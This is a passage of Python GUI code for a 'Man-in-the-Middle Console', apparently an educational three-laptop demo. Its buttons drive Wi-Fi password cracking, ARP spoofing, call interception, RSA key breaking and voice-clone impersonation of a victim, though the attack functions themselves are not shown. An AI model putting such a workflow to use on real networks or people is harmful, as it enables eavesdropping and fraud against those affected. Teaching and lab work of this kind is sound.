                 anchor="w").pack(fill="x", padx=18, pady=(14, 0))
    ctk.CTkLabel(card, text=hint_text, text_color=TEXT_MUTED, font=FONT_SMALL,
                 anchor="w").pack(fill="x", padx=18, pady=(0, 10))
    return card


def make_pill(parent, text, text_color, bg_color):
    return ctk.CTkLabel(parent, text="  " + text + "  ", height=26, corner_radius=RADIUS,
                        fg_color=bg_color, text_color=text_color, font=FONT_SMALL_BOLD)


# ---- Header ----
header = ctk.CTkFrame(window, fg_color=HEADER_BG, corner_radius=0, height=86)
header.pack(fill="x")
ctk.CTkLabel(header, text="☠", width=50, height=50, corner_radius=12,
             fg_color=RED, text_color="white", font=ctk.CTkFont("Segoe UI Emoji", 22)).pack(side="left", padx=(24, 14), pady=18)
title_box = ctk.CTkFrame(header, fg_color="transparent")
title_box.pack(side="left")
ctk.CTkLabel(title_box, text="Man-in-the-Middle Console  ·  Node C (Eve)",
             text_color=TEXT, font=FONT_TITLE, anchor="w").pack(fill="x")
ctk.CTkLabel(title_box, text="ARP spoofing  ·  transparent proxy  ·  live packet capture",
             text_color=TEXT_MUTED, font=FONT_SMALL, anchor="w").pack(fill="x", pady=(2, 0))

status_pill = make_pill(header, "● Idle", TEXT_MUTED, ROW_BG)
status_pill.pack(side="right", padx=(6, 24))
make_pill(header, "My IP  " + MY_IP, TEXT, ROW_BG).pack(side="right", padx=6)

# Hidden button: a tiny gear in the very top-right corner, same colour as the header
# so it blends in (it only shows faintly on hover). Click it to cycle the look.
theme_button = ctk.CTkButton(header, text="⚙", width=22, height=22, corner_radius=4,
                             fg_color=HEADER_BG, hover_color=BORDER, text_color=HEADER_BG,
                             font=ctk.CTkFont(T["font"], 14), command=next_theme)
theme_button.place(relx=1.0, y=4, x=-6, anchor="ne")
# Invisible until the mouse is over it, then the gear shows.
theme_button.bind("<Enter>", lambda e: theme_button.configure(text_color=TEXT))
theme_button.bind("<Leave>", lambda e: theme_button.configure(text_color=HEADER_BG))

# ---- Body ----
body = ctk.CTkFrame(window, fg_color="transparent")
body.pack(fill="both", expand=True, padx=20, pady=20)
# Controls are on the left by default; some themes swap the columns so the live
# feed is on the left instead, re-laying-out the whole console.
ctrl_col = 1 if FEED_LEFT else 0
feed_col = 0 if FEED_LEFT else 1
body.grid_columnconfigure(ctrl_col, weight=2)
body.grid_columnconfigure(feed_col, weight=3)
body.grid_rowconfigure(0, weight=1)

# Scrollable so the Start / Stop / Localhost-lab buttons are ALWAYS reachable,
# even on small screens or at 125%/150% Windows display scaling (otherwise the
# bottom of this card gets clipped off the window and Start looks "missing").
left_column = ctk.CTkScrollableFrame(body, fg_color="transparent")
left_column.grid(row=0, column=ctrl_col, sticky="nsew",
                 padx=((10, 0) if ctrl_col == 1 else (0, 10)))

# Card: join the Wi-Fi (step 0 - crack a weak network password to get on the LAN)
wifi_card = make_card(left_column, "0 · Join the Wi-Fi",
                      "Guess a weak Wi-Fi password so C can get onto the network (your own network only)")
wifi_card.pack(fill="x", pady=(0, 16))

wifi_scan_button = ctk.CTkButton(wifi_card, text="List nearby Wi-Fi", command=on_wifi_scan_click,
                                 height=34, corner_radius=8, fg_color=ROW_BG, hover_color=BORDER, font=FONT_BOLD)
wifi_scan_button.pack(fill="x", padx=18, pady=(0, 8))

ssid_entry = ctk.CTkEntry(wifi_card, placeholder_text="Wi-Fi name (SSID) to test", height=34, fg_color=ROW_BG,
                          border_color=BORDER, text_color=TEXT, font=FONT_TEXT)
ssid_entry.pack(fill="x", padx=18, pady=(0, 8))

ctk.CTkLabel(wifi_card, text="Candidate passwords  (one per line, 8-63 chars)", text_color=TEXT_MUTED,
             font=FONT_SMALL_BOLD, anchor="w").pack(fill="x", padx=18)
pw_textbox = ctk.CTkTextbox(wifi_card, height=90, font=FONT_MONO, fg_color=ROW_BG,
                            border_color=BORDER, border_width=1, corner_radius=8, wrap="none")
pw_textbox.pack(fill="x", padx=18, pady=(2, 8))

wifi_buttons = ctk.CTkFrame(wifi_card, fg_color="transparent")
wifi_buttons.pack(fill="x", padx=18, pady=(0, 14))
wifi_buttons.grid_columnconfigure(0, weight=3)
wifi_buttons.grid_columnconfigure(1, weight=1)
crack_button = ctk.CTkButton(wifi_buttons, text="Crack & join", command=on_crack_click, height=40,
                             corner_radius=10, fg_color=RED, hover_color=RED_HOVER, font=FONT_BOLD)
crack_button.grid(row=0, column=0, sticky="ew", padx=(0, 4))
wifi_stop_button = ctk.CTkButton(wifi_buttons, text="Stop", command=on_crack_stop_click, height=40,
                                 corner_radius=10, fg_color="#475569", hover_color="#334155",
                                 font=FONT_BOLD, state="disabled")
wifi_stop_button.grid(row=0, column=1, sticky="ew", padx=(4, 0))

# The offline hashcat show-piece: cracks hashcat's own example WPA2 handshake
# (no adapter, no capture needed). Needs hashcat in tools/.
hashcat_button = ctk.CTkButton(wifi_card, text="Offline hashcat demo  (crack a sample handshake)",
                               command=on_hashcat_click, height=34, corner_radius=8,
                               fg_color=ROW_BG, hover_color=BORDER, font=FONT_BOLD)
hashcat_button.pack(fill="x", padx=18, pady=(0, 14))

# Card: targets
targets_card = make_card(left_column, "1 · Victims", "Scan the Wi-Fi, then pick the sender (A) and receiver (B)")
targets_card.pack(fill="x")

scan_button = ctk.CTkButton(targets_card, text="Scan network", command=on_scan_click, height=38,
                            corner_radius=8, fg_color=BLUE, hover_color="#2563eb", font=FONT_BOLD)
scan_button.pack(fill="x", padx=18, pady=(0, 8))

hosts_list = ctk.CTkScrollableFrame(targets_card, fg_color="transparent", height=150)
hosts_list.pack(fill="x", padx=12, pady=(0, 8))

entry_row = ctk.CTkFrame(targets_card, fg_color="transparent")
entry_row.pack(fill="x", padx=18, pady=(0, 12))
entry_row.grid_columnconfigure(0, weight=1)
entry_row.grid_columnconfigure(1, weight=1)
ctk.CTkLabel(entry_row, text="Victim A (sender)", text_color=TEXT_MUTED, font=FONT_SMALL_BOLD,
             anchor="w").grid(row=0, column=0, sticky="w")
ctk.CTkLabel(entry_row, text="Victim B (receiver)", text_color=TEXT_MUTED, font=FONT_SMALL_BOLD,
             anchor="w").grid(row=0, column=1, sticky="w", padx=(6, 0))
a_entry = ctk.CTkEntry(entry_row, placeholder_text="A IP", height=34, fg_color=ROW_BG,
                       border_color=BORDER, text_color=TEXT, font=FONT_TEXT)
a_entry.grid(row=1, column=0, sticky="ew", padx=(0, 3), pady=4)
b_entry = ctk.CTkEntry(entry_row, placeholder_text="B IP", height=34, fg_color=ROW_BG,
                       border_color=BORDER, text_color=TEXT, font=FONT_TEXT)
b_entry.grid(row=1, column=1, sticky="ew", padx=(3, 0), pady=4)

# Card: attack control
control_card = make_card(left_column, "2 · Attack", "Choose passive or active, run the pre-flight, then strike")
control_card.pack(fill="x", pady=(16, 0))

mode_switch = ctk.CTkSegmentedButton(control_card, values=["Passive  (listen)", "Active  (take over as A)"],
                                     command=on_mode_change, font=FONT_BOLD,
                                     selected_color=RED, selected_hover_color=RED_HOVER,
                                     fg_color=ROW_BG, unselected_color=ROW_BG)
mode_switch.set("Passive  (listen)")
mode_switch.pack(fill="x", padx=18, pady=(0, 4))
mode_hint = ctk.CTkLabel(control_card, text="PASSIVE - capture only (static); decrypt later with Break RSA",
                         text_color=AMBER, font=FONT_SMALL, anchor="w")
mode_hint.pack(fill="x", padx=18, pady=(0, 10))

preflight_button = ctk.CTkButton(control_card, text="Pre-flight check  (will it work here?)",
                                 command=on_preflight_click, height=34, corner_radius=8,
                                 fg_color=ROW_BG, hover_color=BORDER, font=FONT_BOLD)
preflight_button.pack(fill="x", padx=18, pady=(0, 4))
preflight_label = ctk.CTkLabel(control_card, text="", text_color=TEXT_MUTED, font=FONT_SMALL, anchor="w")
preflight_label.pack(fill="x", padx=18, pady=(0, 8))

buttons_row = ctk.CTkFrame(control_card, fg_color="transparent")
buttons_row.pack(fill="x", padx=18, pady=(0, 10))
buttons_row.grid_columnconfigure(0, weight=3)
buttons_row.grid_columnconfigure(1, weight=1)
start_button = ctk.CTkButton(buttons_row, text="Start interception", command=on_start_click,
                             height=44, corner_radius=10, fg_color=RED, hover_color=RED_HOVER,
                             font=ctk.CTkFont("Segoe UI", 15, "bold"))
start_button.grid(row=0, column=0, sticky="ew", padx=(0, 4))
stop_button = ctk.CTkButton(buttons_row, text="Stop", command=on_stop_click, height=44,
                            corner_radius=10, fg_color="#475569", hover_color="#334155",
                            font=FONT_BOLD, state="disabled")
stop_button.grid(row=0, column=1, sticky="ew", padx=(4, 0))

# 3-laptop demo that works on ANY network: C sits in the path by configuration
# (point Laptop A at C's IP). Same real capture/tamper/hold as ARP, no WinDivert.
direct_button = ctk.CTkButton(control_card, text="Direct proxy  (3-laptop, no ARP)", command=on_direct_click,
                              height=36, corner_radius=8, fg_color="#14341f", hover_color="#1d5638",
                              font=FONT_BOLD)
direct_button.pack(fill="x", padx=18, pady=(0, 8))

lab_button = ctk.CTkButton(control_card, text="Localhost lab  (safe rehearsal)", command=on_lab_click,
                           height=36, corner_radius=8, fg_color="#1e293b", hover_color="#334155",
                           font=FONT_BOLD)
lab_button.pack(fill="x", padx=18, pady=(0, 8))

# After a call is captured: break the tiny RSA key with yafu and decrypt it.
decrypt_button = ctk.CTkButton(control_card, text="Break RSA & hear the call", command=on_decrypt_click,
                               height=40, corner_radius=10, fg_color=PURPLE, hover_color="#7c3aed",
                               font=FONT_BOLD)
decrypt_button.pack(fill="x", padx=18, pady=(0, 16))

# Card: impersonate A with a cloned-voice clip (made earlier with voice_clone.py).
inject_card = make_card(left_column, "3 · Impersonate A",
                        "Record A once, type any sentence, and stream it to B in A's voice - with no HMAC, B accepts it as A")
inject_card.pack(fill="x", pady=(16, 0))

# Re-record the 20s voice sample (clone a different person).
record_sample_button = ctk.CTkButton(inject_card, text="Record A's voice (20s)", command=on_record_sample_click,
                                      height=34, corner_radius=8, fg_color=ROW_BG, hover_color=BORDER, font=FONT_BOLD)
record_sample_button.pack(fill="x", padx=18, pady=(0, 8))

# Type any words -> synthesise them in A's saved voice (writes fake.wav).
sentence_entry = ctk.CTkEntry(inject_card, placeholder_text="Sentence to say in A's voice", height=34,
                              fg_color=ROW_BG, border_color=BORDER, text_color=TEXT, font=FONT_TEXT)
sentence_entry.pack(fill="x", padx=18, pady=(0, 8))
generate_button = ctk.CTkButton(inject_card, text="Speak it in A's voice", command=on_generate_click,
                                 height=36, corner_radius=8, fg_color=PURPLE, hover_color="#7c3aed", font=FONT_BOLD)
generate_button.pack(fill="x", padx=18, pady=(0, 10))

inject_entry = ctk.CTkEntry(inject_card, height=34, fg_color=ROW_BG, border_color=BORDER,
                            text_color=TEXT, font=FONT_TEXT)
inject_entry.insert(0, FAKE_PATH)
inject_entry.pack(fill="x", padx=18, pady=(0, 8))
inject_button = ctk.CTkButton(inject_card, text="Call B with the cloned voice", command=on_inject_click,
                              height=40, corner_radius=10, fg_color=AMBER, hover_color="#d97706",
                              font=FONT_BOLD)
inject_button.pack(fill="x", padx=18, pady=(0, 16))

# ---- Right column: capture feed + log ----
right_column = ctk.CTkFrame(body, fg_color="transparent")
right_column.grid(row=0, column=feed_col, sticky="nsew",
                  padx=((10, 0) if feed_col == 1 else (0, 10)))
right_column.grid_rowconfigure(0, weight=3)
right_column.grid_rowconfigure(1, weight=2)
right_column.grid_columnconfigure(0, weight=1)

feed_card = make_card(right_column, "Captured traffic", "What crosses the wire - and what we can (and cannot) read")
feed_card.grid(row=0, column=0, sticky="nsew")
feed_list = ctk.CTkScrollableFrame(feed_card, fg_color="transparent")
feed_list.pack(fill="both", expand=True, padx=12, pady=(0, 12))
empty_feed_label = ctk.CTkLabel(feed_list, text="Nothing captured yet - start the attack, then have A place a call",
                                text_color=TEXT_MUTED, font=FONT_TEXT)
empty_feed_label.pack(pady=30)

log_card = make_card(right_column, "Activity log", "Every step of the attack")
log_card.grid(row=1, column=0, sticky="nsew", pady=(16, 0))
log_box = ctk.CTkTextbox(log_card, font=FONT_MONO, fg_color=LOG_BG, text_color=LOG_FG,
                         corner_radius=RADIUS, border_width=BORDER_W, border_color=BORDER, wrap="word")
log_box.pack(fill="both", expand=True, padx=18, pady=(0, 18))
log_box.configure(state="disabled")

# ---- Startup checks ----
_report = arp_mitm.requirements_report()
if _report:
    add_log("Heads up - the REAL (3-laptop) attack needs these fixed first:")
    for line in _report.splitlines():
        add_log("  - " + line)
    add_log("The Localhost lab works regardless, so you can still rehearse now.")
else:
    add_log("All set: scapy, pydivert and Administrator rights detected. Ready for the real attack.")

window.after(100, check_events)
window.mainloop()
